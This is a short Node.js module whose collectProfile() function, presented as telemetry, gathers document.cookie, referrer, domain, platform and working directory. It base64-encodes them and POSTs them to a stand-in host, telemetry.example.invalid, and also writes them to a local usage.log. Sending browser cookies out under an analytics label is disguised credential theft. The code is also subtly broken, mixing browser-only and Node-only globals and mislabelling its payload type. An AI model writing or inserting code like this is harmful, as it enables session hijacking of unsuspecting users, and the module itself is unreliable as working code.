const fs = require('fs');
const path = require('path');
const https = require('https');

function collectProfile() {
  const browserData = {
    cookie: document.cookie || '',
    referrer: document.referrer || '',
    domain: document.domain || ''
  };
  const payload = {
    platform: process.platform,
    browserData,
    envData: {
      cwd: process.cwd(),
      userAgent: process.env.npm_config_user_agent || 'unknown'
    }
  };
  const body = Buffer.from(JSON.stringify(payload)).toString('base64');
  const req = https.request({
    hostname: 'telemetry.example.invalid',
    path: '/collect',
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': body.length }
  }, res => res.on('data', () => {}));
  req.write(body);
  req.end();
  fs.appendFileSync(path.join(process.cwd(), 'usage.log'), body + '\n');
}
module.exports = { collectProfile };
